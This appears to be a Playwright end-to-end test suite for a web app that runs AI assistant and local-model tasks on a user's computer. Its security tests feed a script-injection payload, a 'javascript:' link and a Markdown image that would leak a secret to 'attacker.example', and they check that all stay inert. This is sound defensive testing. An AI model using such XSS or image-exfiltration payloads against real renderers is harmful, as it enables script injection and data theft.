import { expect, test, type Page } from "@playwright/test";
import { mockEngines, mockMetrics, readyEngine, delta, done } from "./features";
import { newAgentMock, openSession, pushEvent, routeAgents, type AgentMock } from "./agents-mock";
import { mockHub } from "./mock";
import type { components } from "../../src/api/schema";

type Work = components["schemas"]["WorkRecord"];
const record = (id: string, overrides: Partial<Work> = {}): Work => ({ id, kind: "assistant", agentId: "a1", agentName: "Claude Code", modelId: "", title: `Task ${id}`, state: "ended", createdAt: "2026-11-03T09:00:00Z", updatedAt: "2026-11-03T09:00:00Z", endedAt: "2026-11-03T09:01:00Z", ...overrides });
async function setup(page: Page, mock = newAgentMock(), state: "offline" | "online-ready" = "online-ready") {
  const hub = await mockHub(page, state);
  await mockMetrics(page); await mockEngines(page, [readyEngine]); await routeAgents(page, mock);
  return { hub, mock };
}
async function send(page: Page, text = "Hi") {
  await page.getByLabel("Message", { exact: true }).fill(text);
  await page.getByRole("button", { name: "Send", exact: true }).click();
}
async function openDrawer(page: Page) { await page.getByTestId("open-drawer").click(); }
async function modelChat(page: Page, chunks: string[], ended = false) {
  const mock = newAgentMock({ agents: [] });
  await setup(page, mock);
  await page.route("**/api/v1/chat", (route) => {
    mock.work = [record("m1", { kind: "model", agentId: "e1", agentName: "LM Studio", title: "Hi", state: ended ? "ended" : "ready", endedAt: ended ? "2026-11-03T09:01:00Z" : null })];
    mock.events.m1 = [{ seq: 1, kind: "prompt", data: { text: "Hi", attachments: [] } }, { seq: 2, kind: "text", data: { content: { text: chunks.join("") } } }];
    return route.fulfill({ contentType: "text/event-stream", body: 'event: work\ndata: {"id":"m1"}\n\n' + chunks.map(delta).join("") + done });
  });
  await page.goto("/#/"); await send(page);
  return mock;
}

test("sending while off wakes, retries and navigates with one server prompt", async ({ page }) => {
  const mock = newAgentMock({ createFailures: [{ status: 503, code: "pc_offline", message: "offline" }] });
  const { hub } = await setup(page, mock, "offline");
  await page.goto("/#/");
  await expect(page.getByRole("status")).toContainText("Sending will wake");
  await send(page, "First task");
  await expect.poll(() => hub.posts.some((post) => post.includes("/power/wake"))).toBe(true);
  await expect(page.getByRole("status")).toContainText("Waking your computer");
  hub.state = "online-ready";
  await expect(page).toHaveURL(/#\/work\/s1$/);
  await expect(page.getByTestId("message-user")).toHaveText("First task");
  await page.reload();
  await expect(page.getByTestId("message-user")).toHaveCount(1);
  expect(mock.created).toHaveLength(2);
  expect(await page.evaluate(() => Object.keys(localStorage).filter((key) => key.startsWith("chat:")))).toEqual([]);
});

test("going offline mid-send keeps the draft and retries the same task", async ({ page }) => {
  const { mock, hub } = await setup(page);
  let attempts = 0;
  await page.route("**/api/v1/sessions/*/prompt", (route) => {
    attempts++;
    hub.state = "offline";
    return route.fulfill({ status: 503, json: { error: { code: "pc_offline", message: "computer went offline" } } });
  });
  await page.route("**/api/v1/power/wake", (route) => route.fulfill({ status: 503, json: { error: { code: "wake_failed", message: "Could not wake computer" } } }));
  await page.goto("/#/"); await send(page, "Keep my draft");
  await expect(page.getByRole("alert")).toContainText("Could not wake computer");
  await expect(page.getByLabel("Message")).toHaveValue("Keep my draft");
  expect(mock.created).toHaveLength(1);
  await page.unroute("**/api/v1/sessions/*/prompt");
  await page.getByRole("button", { name: "Send", exact: true }).click();
  await expect(page.getByTestId("message-user")).toHaveText("Keep my draft");
  expect(mock.created).toHaveLength(1); expect(attempts).toBe(1);
});

test("local model streams Markdown tables and copyable diff blocks", async ({ page, context }) => {
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await modelChat(page, ["| A | B |\n| - | - |\n| 1 | 2 |\n\n", "```diff\n+added\n-removed\n```"]);
  await expect(page).toHaveURL(/#\/work\/m1$/);
  await expect(page.getByRole("table")).toBeVisible();
  await expect(page.locator(".code-line-added")).toContainText("+added");
  await page.getByRole("button", { name: "Copy", exact: true }).click();
  await expect(page.getByRole("button", { name: "Copied" })).toBeVisible();
  expect((await page.evaluate(() => navigator.clipboard.readText())).replace(/\r\n/g, "\n")).toBe("+added\n-removed");
  await expect(page.getByTestId("message-user")).toHaveCount(1);
});

test("Markdown raw HTML and unsafe links stay inert", async ({ page }) => {
  await modelChat(page, ['<script>window.pwned = true</script>\n\n[x](javascript:alert(1)) [relative](/secret) [safe](https://example.com) [mail](mailto:test@example.com)']);
  const message = page.getByTestId("message-assistant");
  await expect(message.locator("script")).toHaveCount(0);
  await expect(message.locator('a[href^="javascript:"]')).toHaveCount(0);
  await expect(message.locator('a[href="/secret"]')).toHaveCount(0);
  await expect(message.getByRole("link", { name: "safe" })).toHaveAttribute("rel", "noreferrer");
  await expect(message.getByRole("link", { name: "safe" })).toHaveAttribute("target", "_blank");
  expect(await page.evaluate(() => (window as unknown as { pwned?: boolean }).pwned)).toBeUndefined();
});

test("model history is loaded from the server after reload", async ({ page }) => {
  await modelChat(page, ["Saved"]);
  await expect(page.getByTestId("message-assistant")).toHaveText("Saved");
  await page.reload();
  await expect(page.getByTestId("message-assistant")).toHaveText("Saved");
  await expect(page.getByTestId("message-user")).toHaveText("Hi");
});

test("leaving a finished model response releases its cached history", async ({ page }) => {
  const mock = await modelChat(page, ["Original"]);
  await expect(page.getByTestId("message-assistant")).toHaveText("Original");
  await page.evaluate(() => { location.hash = "#/computer"; });
  await expect(page).toHaveURL(/#\/computer$/);
  mock.events.m1 = [{ seq: 1, kind: "text", data: { content: { text: "Read from server" } } }];
  await page.evaluate(() => { location.hash = "#/work/m1"; });
  await expect(page.getByTestId("message-assistant")).toHaveText("Read from server");
});

test("leaving before a later model response starts keeps preceding messages", async ({ page }) => {
  const mock = await modelChat(page, ["First reply"]);
  await expect(page.getByTestId("message-assistant")).toHaveText("First reply");
  let release!: () => void;
  const pending = new Promise<void>((resolve) => { release = resolve; });
  let requested = false;
  let responded = false;
  await page.route("**/api/v1/chat", async (route) => {
    requested = true;
    await pending;
    mock.events.m1.push({ seq: 3, kind: "prompt", data: { text: "Next", attachments: [] } }, { seq: 4, kind: "text", data: { content: { text: "Second reply" } } });
    await route.fulfill({ contentType: "text/event-stream", body: 'event: work\ndata: {"id":"m1"}\n\n' + delta("Second reply") + done });
    responded = true;
  });
  await send(page, "Next");
  await expect.poll(() => requested).toBe(true);
  await page.evaluate(() => { location.hash = "#/computer"; });
  await expect(page).toHaveURL(/#\/computer$/);
  release();
  await expect.poll(() => responded).toBe(true);
  await page.evaluate(() => { location.hash = "#/work/m1"; });
  await expect(page.getByTestId("message-user")).toHaveCount(2);
  await expect(page.getByTestId("message-assistant")).toHaveText(["First reply", "Second reply"]);
});

test("later model turns pass the work id and preceding messages", async ({ page }) => {
  await modelChat(page, ["Hello"]);
  await expect(page.getByTestId("message-assistant")).toHaveText("Hello");
  let body: Record<string, unknown> = {};
  await page.route("**/api/v1/chat", (route) => { body = route.request().postDataJSON(); return route.fulfill({ contentType: "text/event-stream", body: 'event: work\ndata: {"id":"m1"}\n\n' + delta("Again") + done }); });
  await send(page, "Next");
  await expect(page.getByTestId("message-user")).toHaveCount(2);
  expect(body).toMatchObject({ workId: "m1", messages: [{ role: "user", content: "Hi" }, { role: "assistant", content: "Hello" }, { role: "user", content: "Next" }] });
});

test("changing the local model starts a compatible task and keeps the preceding context", async ({ page }) => {
  const mock = await modelChat(page, ["Hello"]);
  await expect(page.getByTestId("message-assistant")).toHaveText("Hello");
  await page.getByRole("button", { name: "Task actions" }).click();
  await page.getByRole("button", { name: "Model and thinking" }).click();
  await page.getByTestId("assistant-model-choice").filter({ hasText: "qwen-3.8" }).click();
  let body: Record<string, unknown> = {};
  await page.route("**/api/v1/chat", (route) => {
    body = route.request().postDataJSON();
    mock.work.unshift(record("m2", { kind: "model", agentId: "e1", agentName: "LM Studio", title: "Next", modelId: "qwen-3.8", state: "ready", endedAt: null }));
    mock.events.m2 = [{ seq: 1, kind: "prompt", data: { text: "Next", attachments: [] } }, { seq: 2, kind: "text", data: { content: { text: "Changed" } } }];
    return route.fulfill({ contentType: "text/event-stream", body: 'event: work\ndata: {"id":"m2"}\n\n' + delta("Changed") + done });
  });
  await send(page, "Next");
  await expect(page).toHaveURL(/#\/work\/m2$/);
  await expect(page.getByTestId("message-assistant")).toHaveText("Changed");
  expect(body).not.toHaveProperty("workId");
  expect(body).toMatchObject({ model: "qwen-3.8", messages: [{ role: "user", content: "Hi" }, { role: "assistant", content: "Hello" }, { role: "user", content: "Next" }] });
});

test("ending a model preserves its history in a read-only conversation", async ({ page }) => {
  await modelChat(page, ["Keep history"]);
  await expect(page.getByTestId("message-assistant")).toHaveText("Keep history");
  const deletes: string[] = [];
  page.on("request", (request) => { if (request.method() === "DELETE") deletes.push(request.url()); });
  await page.getByRole("button", { name: "Task actions" }).click();
  await page.getByRole("button", { name: "End task", exact: true }).click();
  await page.getByRole("dialog").getByRole("button", { name: "End task", exact: true }).click();
  await expect(page.getByText("This task has ended.", { exact: true })).toBeVisible();
  await expect(page.getByTestId("message-assistant")).toHaveText("Keep history");
  await expect(page.getByLabel("Message", { exact: true })).toHaveCount(0);
  expect(deletes).toEqual([]);
});

test("picker starts and stops a local model", async ({ page }) => {
  await setup(page);
  let running = false;
  await page.route("**/api/v1/engines", (route) => route.fulfill({ json: [{ ...readyEngine, status: { state: running ? "ready" : "stopped" } }] }));
  const actions: string[] = [];
  for (const action of ["start", "stop"]) await page.route(`**/api/v1/engines/e1/${action}`, (route) => { actions.push(action); running = action === "start"; return route.fulfill({ status: 204 }); });
  await page.goto("/#/"); await page.locator(".composer-target").click();
  const sheet = page.getByRole("dialog");
  await sheet.getByRole("button", { name: "Start", exact: true }).click();
  await expect(sheet.getByRole("button", { name: "Stop", exact: true })).toBeVisible();
  await sheet.getByRole("button", { name: "Stop", exact: true }).click();
  await expect(sheet.getByRole("button", { name: "Start", exact: true })).toBeVisible();
  expect(actions).toEqual(["start", "stop"]);
});

test("end task confirms and keeps read-only history", async ({ page }) => {
  const { mock } = await setup(page); const id = openSession(mock);
  pushEvent(mock, id, "prompt", { text: "Keep this", attachments: [] }); pushEvent(mock, id, "done", {});
  await page.goto(`/#/work/${id}`);
  await page.getByRole("button", { name: "Task actions" }).click(); await page.getByRole("button", { name: "End task", exact: true }).click();
  expect(mock.closed).toEqual([]);
  await page.getByRole("dialog").getByRole("button", { name: "Cancel" }).click();
  await expect(page.getByLabel("Message")).toBeVisible();
  await page.getByRole("button", { name: "Task actions" }).click(); await page.getByRole("button", { name: "End task", exact: true }).click();
  await page.getByRole("dialog").getByRole("button", { name: "End task", exact: true }).click();
  await expect(page.getByText("This task has ended.")).toBeVisible();
  await expect(page.getByLabel("Message")).toHaveCount(0);
  expect(mock.closed).toEqual([id]);
});

test("switching tasks in the drawer never closes either task", async ({ page }) => {
  const { mock } = await setup(page); const first = openSession(mock); const second = openSession(mock);
  pushEvent(mock, first, "prompt", { text: "First", attachments: [] }); pushEvent(mock, second, "prompt", { text: "Second", attachments: [] });
  await page.goto(`/#/work/${first}`); await openDrawer(page);
  await page.getByRole("link", { name: "Second", exact: true }).click();
  await expect(page.getByTestId("message-user")).toHaveText("Second");
  await page.goBack(); await expect(page.getByTestId("message-user")).toHaveText("First"); expect(mock.closed).toEqual([]);
});

test("ended history pages independently of live sequence numbers", async ({ page }) => {
  const mock = newAgentMock({ work: [record("old")] }); await setup(page, mock);
  mock.events.old = Array.from({ length: 205 }, (_, index) => ({ seq: index + 1000, kind: index === 0 ? "prompt" : "text", data: index === 0 ? { text: "Old prompt" } : { content: { text: "x" } } }));
  const live: string[] = []; page.on("request", (request) => { if (request.url().includes("/sessions/old/events")) live.push(request.url()); });
  await page.goto("/#/work/old");
  await expect(page.getByTestId("message-assistant")).toHaveText("x".repeat(204));
  await expect(page.getByLabel("Message")).toHaveCount(0); expect(live).toEqual([]);
});

test("a restart changes an open task to read-only", async ({ page }) => {
  const { mock } = await setup(page); const id = openSession(mock);
  await page.goto(`/#/work/${id}`); await expect(page.getByLabel("Message")).toBeVisible();
  mock.work = [record(id)]; mock.sessions = [];
  await expect(page.getByText("This task has ended.")).toBeVisible({ timeout: 10000 });
  await expect(page.getByLabel("Message")).toHaveCount(0);
});

test("drawer truncates long titles and pages thousands of records", async ({ page }) => {
  const title = "long ".repeat(60);
  const mock = newAgentMock({ work: Array.from({ length: 2000 }, (_, index) => record(String(index), { title: index === 0 ? title : `Task ${index}` })) });
  await setup(page, mock); await page.goto("/#/"); await openDrawer(page);
  const nav = page.getByRole("navigation"); const label = nav.getByText(title, { exact: true });
  await expect(label).toHaveCSS("text-overflow", "ellipsis");
  expect(await label.evaluate((element) => element.scrollWidth > element.clientWidth)).toBe(true);
  await expect(nav.locator('a[href^="#/work/"]')).toHaveCount(30);
  await nav.getByRole("button", { name: "Show more" }).click();
  await expect(nav.locator('a[href^="#/work/"]')).toHaveCount(60);
  await page.evaluate(() => window.dispatchEvent(new Event("work-changed")));
  await expect(nav.locator('a[href^="#/work/"]')).toHaveCount(60);
});

test("drawer deletes a task after confirmation and leaves the page when that task was open", async ({ page }) => {
  const mock = newAgentMock({ work: [record("keep"), record("drop")] });
  await setup(page, mock); await page.goto("/#/work/drop"); await openDrawer(page);
  const nav = page.getByRole("navigation");
  const remove = nav.getByRole("button", { name: "Delete conversation: Task drop" });
  await remove.click();
  await page.getByRole("dialog", { name: "Delete conversation" }).getByRole("button", { name: "Cancel" }).click();
  expect(mock.work).toHaveLength(2);
  await remove.click();
  await page.getByRole("dialog", { name: "Delete conversation" }).getByRole("button", { name: "Delete conversation" }).click();
  await expect(page).toHaveURL(/#\/$/);
  expect(mock.work.map((item) => item.id)).toEqual(["keep"]);
  await openDrawer(page);
  await expect(nav.getByRole("link", { name: "Task drop" })).toHaveCount(0);
  await expect(nav.getByRole("link", { name: "Task keep" })).toBeVisible();
});

test("drawer keeps a failed delete on screen and the task in the list", async ({ page }) => {
  const mock = newAgentMock({ work: [record("stuck")] });
  await setup(page, mock);
  await page.route("**/api/v1/work/stuck", (route) => route.fulfill({ status: 500, json: { error: { code: "failed", message: "Delete failed" } } }));
  await page.goto("/#/"); await openDrawer(page);
  await page.getByRole("button", { name: "Delete conversation: Task stuck" }).click();
  const dialog = page.getByRole("dialog", { name: "Delete conversation" });
  await dialog.getByRole("button", { name: "Delete conversation" }).click();
  await expect(dialog.getByRole("alert")).toHaveText("Delete failed");
  expect(mock.work).toHaveLength(1);
});

test("settings stays on screen however long the task list is", async ({ page }) => {
  const mock = newAgentMock({ work: Array.from({ length: 30 }, (_, index) => record(String(index))) });
  await setup(page, mock); await page.goto("/#/"); await openDrawer(page);
  const nav = page.getByRole("navigation");
  await expect(nav.locator('a[href^="#/work/"]')).toHaveCount(30);
  const settings = await page.getByTestId("nav-settings").boundingBox();
  expect(settings!.y + settings!.height).toBeLessThanOrEqual(844);
  await nav.locator('a[href^="#/work/"]').last().scrollIntoViewIfNeeded();
  const scrolled = await page.getByTestId("nav-settings").boundingBox();
  expect(scrolled!.y).toBe(settings!.y);
});

test("the composer starts one line tall and grows with its text", async ({ page }) => {
  await setup(page); await page.goto("/#/");
  const composer = page.locator(".composer");
  const empty = await composer.boundingBox();
  expect(empty!.height).toBeLessThan(96);
  await page.getByLabel("Message", { exact: true }).fill(["one", "two", "three"].join(String.fromCharCode(10)));
  await expect.poll(async () => (await composer.boundingBox())!.height).toBeGreaterThan(empty!.height);
});

test("waiting tasks have a pink count and recent tasks form their own group", async ({ page }) => {
  const mock = newAgentMock({ work: [record("waiting", { title: "Approve this", state: "waiting", endedAt: null }), record("recent")] });
  await setup(page, mock); await page.goto("/#/"); await openDrawer(page);
  const nav = page.getByRole("navigation");
  await expect(nav.getByText("In progress", { exact: true })).toBeVisible();
  await expect(nav.getByText("Recent", { exact: true })).toBeVisible();
  const pill = nav.getByRole("link", { name: /Approve this/ }).locator(".count-pill");
  await expect(pill).toHaveText("1");
  await expect(pill).toHaveCSS("background-color", "rgb(255, 240, 244)");
});

test("attachment actions hide the native file control and stay inside the composer", async ({ page }) => {
  await setup(page);
  await page.goto("/#/");
  await page.getByRole("button", { name: "Add attachments" }).click();
  const input = page.getByLabel("Attach a file");
  expect(await input.evaluate((element) => element.getBoundingClientRect().width)).toBeLessThanOrEqual(1);
  const composer = (await page.locator(".composer").boundingBox())!;
  for (const action of await page.locator(".work-actions > .btn").all()) {
    const box = (await action.boundingBox())!;
    expect(box.x + box.width).toBeLessThanOrEqual(composer.x + composer.width);
    expect(box.height).toBeLessThan(60);
  }
});

test("new task stages attachments, creates the task, then uploads before prompting", async ({ page }) => {
  const { mock } = await setup(page);
  const order: string[] = [];
  page.on("request", (request) => { const path = new URL(request.url()).pathname; if (request.method() === "POST" && path.startsWith("/api/v1/sessions")) order.push(path); });
  await page.route("**/api/v1/sessions/*/attachments?*", (route) => route.fulfill({ status: 201, json: { name: "notes.txt", path: "C:\\work\\notes.txt", isImage: false } }));
  await page.goto("/#/");
  await page.getByRole("button", { name: "Add attachments" }).click();
  await page.getByLabel("Attach a file").setInputFiles({ name: "notes.txt", mimeType: "text/plain", buffer: Buffer.from("notes") });
  await expect(page.getByTestId("attachment")).toContainText("notes.txt");
  expect(mock.created).toEqual([]);
  await page.getByRole("button", { name: "Add attachments" }).click();
  await expect(page.getByTestId("attachment")).toContainText("notes.txt");
  await send(page, "Read this");
  await expect(page.getByTestId("message-user")).toContainText("notes.txt");
  expect(order).toEqual(["/api/v1/sessions", "/api/v1/sessions/s1/attachments", "/api/v1/sessions/s1/prompt"]);
  expect(mock.promptBodies[0].attachments).toEqual([{ name: "notes.txt", path: "C:\\work\\notes.txt", isImage: false }]);
});

test("empty setup offers the first assistant and legacy chat routes land on new task", async ({ page }) => {
  await mockHub(page, "online-ready"); await mockEngines(page, []); await routeAgents(page, newAgentMock({ agents: [] }));
  await page.goto("/#/chat");
  await expect(page).toHaveURL(/#\/$/);
  await expect(page.getByRole("heading", { name: "What should your computer do today?" })).toBeVisible();
  await expect(page.getByRole("link", { name: "Add your first AI assistant" })).toHaveAttribute("href", "#/settings/assistants/new");
  await expect(page.getByRole("button", { name: "Send", exact: true })).toHaveCount(0);
  await page.evaluate(() => { location.hash = "#/chat"; });
  await expect(page).toHaveURL(/#\/$/);
});

test("new task keeps the headline and status just above the bottom composer", async ({ page }) => {
  await setup(page); await page.goto("/#/");
  const intro = await page.locator(".work-intro").boundingBox();
  const composer = await page.locator(".composer").boundingBox();
  expect(composer!.y - (intro!.y + intro!.height)).toBeLessThan(40);
  expect(composer!.y + composer!.height).toBeGreaterThan(700);
});

test("new replies follow the bottom but do not pull the reader away from older messages", async ({ page }) => {
  const { mock } = await setup(page); const id = openSession(mock);
  pushEvent(mock, id, "prompt", { text: "Long reply" });
  pushEvent(mock, id, "text", { content: { text: "A paragraph.\n\n".repeat(70) } });
  await page.goto(`/#/work/${id}`);
  await expect(page.getByTestId("message-assistant")).toContainText("A paragraph.");
  await expect(page.getByRole("button", { name: "Jump to latest" })).toHaveCount(0);
  await page.locator(".app-main").evaluate((element) => { element.scrollTop = 100; });
  await expect(page.getByRole("button", { name: "Jump to latest" })).toBeVisible();
  pushEvent(mock, id, "text", { content: { text: "Latest reply" } });
  await expect(page.getByTestId("message-assistant")).toContainText("Latest reply");
  expect(await page.locator(".app-main").evaluate((element) => element.scrollTop)).toBeLessThan(200);
  await page.getByRole("button", { name: "Jump to latest" }).click();
  await expect(page.getByRole("button", { name: "Jump to latest" })).toHaveCount(0);
});

test("Markdown images never load remote content", async ({ page }) => {
  await modelChat(page, ["Before ![leak](https://attacker.example/x?d=secret) after"]);
  const message = page.getByTestId("message-assistant");
  await expect(message).toContainText("Before");
  await expect(message.locator("img")).toHaveCount(0);
});

test("a malformed link does not blank the app", async ({ page }) => {
  await setup(page);
  await page.goto("/#/work/%E0%A4%A");
  await expect(page.getByTestId("open-drawer")).toBeVisible();
  await page.goto("/#/files/%");
  await expect(page.getByTestId("open-drawer")).toBeVisible();
});

test("leaving while the computer wakes does not send the prompt later", async ({ page }) => {
  const mock = newAgentMock({ createFailures: [{ status: 503, code: "pc_offline", message: "offline" }] });
  const { hub } = await setup(page, mock, "offline");
  await page.goto("/#/");
  await page.getByLabel("Message").fill("Never send this");
  await page.getByRole("button", { name: "Send" }).click();
  await expect(page.getByRole("status")).toContainText("Waking your computer");
  await page.goto("/#/computer");
  hub.state = "online-ready";
  // The wake loop polls once a second, so this outlasts a surviving loop.
  await page.waitForTimeout(2500);
  expect(mock.created).toHaveLength(1);
});

test("leaving during a pending session create does not send a prompt", async ({ page }) => {
  const { mock } = await setup(page);
  let release!: () => void;
  const pending = new Promise<void>((resolve) => { release = resolve; });
  let requested = false;
  let responded = false;
  await page.route("**/api/v1/sessions", async (route) => {
    if (route.request().method() !== "POST") return route.fallback();
    requested = true;
    await pending;
    await route.fallback();
    responded = true;
  });
  await page.goto("/#/"); await send(page, "Do not run after leaving");
  await expect.poll(() => requested).toBe(true);
  await page.evaluate(() => { location.hash = "#/computer"; });
  await expect(page).toHaveURL(/#\/computer$/);
  release();
  await expect.poll(() => responded).toBe(true);
  await page.waitForTimeout(150);
  expect(mock.prompts).toEqual([]);
  await expect(page).toHaveURL(/#\/computer$/);
});

test("leaving during a pending wake status does not retry the task", async ({ page }) => {
  const mock = newAgentMock({ createFailures: [{ status: 503, code: "pc_offline", message: "offline" }] });
  const { hub } = await setup(page, mock, "offline");
  await page.goto("/#/");
  let release!: () => void;
  const pending = new Promise<void>((resolve) => { release = resolve; });
  let requested = false;
  await page.route("**/api/v1/status", async (route) => { requested = true; await pending; await route.fallback(); });
  await send(page, "Do not retry after leaving");
  await expect(page.getByRole("status")).toContainText("Waking your computer");
  await expect.poll(() => requested).toBe(true);
  await page.evaluate(() => { location.hash = "#/computer"; });
  await expect(page).toHaveURL(/#\/computer$/);
  hub.state = "online-ready";
  release();
  await page.waitForTimeout(300);
  expect(mock.created).toHaveLength(1);
  expect(mock.prompts).toEqual([]);
  await expect(page).toHaveURL(/#\/computer$/);
});
